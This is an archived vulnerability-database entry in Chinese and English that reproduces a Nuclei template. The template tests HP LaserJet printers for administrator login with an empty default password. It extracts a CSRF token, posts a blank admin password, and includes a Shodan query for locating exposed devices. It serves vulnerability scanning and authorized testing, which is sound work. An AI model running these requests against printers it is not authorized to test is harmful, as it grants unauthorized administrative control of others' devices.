---
title: 'hp-printer-default-login: Hewlett Packard LaserJet Printer - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hewlett Packard LaserJet Printer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hp/hp-printer-default-login.yaml
biupoc_url: https://poc.biu.life/ti/d47Tpw6KMreODbciz8OkAHknzDX3Lj8oXYS7q1UuVbzjL5wejd5r1zZw7ayoFGGjfGd7ZCrsbnFWbT8yoCcU1N8El53eDiiLlgJ67uIvaRFNDFn3mvQS
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hp/hp-printer-default-login.yaml
- https://h30434.www3.hp.com/t5/Printers-Archive-Read-Only/Default-username-password/td-p/6273414
- https://community.spiceworks.com/t/what-is-the-default-admin-password-for-hp-laserjet-m110we-printer/830123
- https://www.joshualowcock.com/guide/guide-hp-printers-default-username-and-default-password-for-the-web-interface/
- https://support.hp.com/us-en/document/ish_5670395-5578586-16
- https://support.hp.com/hk-en/document/ish_8526966-8527011-16
- https://h30434.www3.hp.com/t5/Printers-Knowledge-Base/HP-Laser-Printers-locate-EWS-Administrator-Password/ta-p/7702855
- https://www.passwarden.com/help/use-cases/hp-printer-default-password
---

# hp-printer-default-login: Hewlett Packard LaserJet Printer - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d47Tpw6KMreODbciz8OkAHknzDX3Lj8oXYS7q1UuVbzjL5wejd5r1zZw7ayoFGGjfGd7ZCrsbnFWbT8yoCcU1N8El53eDiiLlgJ67uIvaRFNDFn3mvQS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hewlett Packard LaserJet Printer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HP printers often allow administrative access without requiring a password by default. This behavior enables anyone to log in as the Administrator without authentication, potentially exposing sensitive settings or functions.

## PoC

```yaml
id: hp-printer-default-login

info:
  name: Hewlett Packard LaserJet Printer - Default Login
  author: JohnAsbjorn
  severity: high
  description: |
    HP printers often allow administrative access without requiring a password by default. This behavior enables anyone to log in as the Administrator without authentication, potentially exposing sensitive settings or functions.
  reference:
    - https://h30434.www3.hp.com/t5/Printing-Errors-or-Lights-Stuck-Print-Jobs/What-is-the-user-name-and-password-in-Embedded-Web-Server/td-p/6165417
  metadata:
    verified: true
    shodan-query: html:"hp/device/SignIn/Index"
    max-request: 2
  tags: hp,printer,default-login,intrusive,vuln

http:
  - raw:
      - |
        GET /hp/device/SignIn/Index HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: identity
        Accept-Language: en

    extractors:
      - type: regex
        name: token
        part: body
        group: 1
        regex:
          - 'id="CSRFToken" name="CSRFToken" value="([^"]+)"'
        internal: true

  - raw:
      - |
        POST /hp/device/SignIn/Index HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: identity
        Content-Type: application/x-www-form-urlencoded
        Origin: {{RootURL}}
        Referer: {{RootURL}}/hp/device/SignIn/Index

        CSRFToken={{token}}&agentIdSelect=hp_EmbeddedPin_v1&PinDropDown=AdminItem&PasswordTextBox=&signInOk=Sign+In

    redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "User: Administrator"
          - "Sign out"
        condition: and

      - type: regex
        part: header
        regex:
          - 'Set-Cookie: .*session.*'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100abaa7d6de39d7e9d358422c03ba59b3d532832fa8416ca2f2b61a7fb7654f997022100fac2013d38ae2d74a611cc0368cd25b2c57396cc1afeb87d3140f310a447ae44:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hp-printer-default-login-hewlett-packard-laserjet-printer-default-login.yaml`](../../pocs/2025/2025_hp-printer-default-login-hewlett-packard-laserjet-printer-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hp/hp-printer-default-login.yaml
- https://h30434.www3.hp.com/t5/Printers-Archive-Read-Only/Default-username-password/td-p/6273414
- https://community.spiceworks.com/t/what-is-the-default-admin-password-for-hp-laserjet-m110we-printer/830123
- https://www.joshualowcock.com/guide/guide-hp-printers-default-username-and-default-password-for-the-web-interface/
- https://support.hp.com/us-en/document/ish_5670395-5578586-16
- https://support.hp.com/hk-en/document/ish_8526966-8527011-16
- https://h30434.www3.hp.com/t5/Printers-Knowledge-Base/HP-Laser-Printers-locate-EWS-Administrator-Password/ta-p/7702855
- https://www.passwarden.com/help/use-cases/hp-printer-default-password
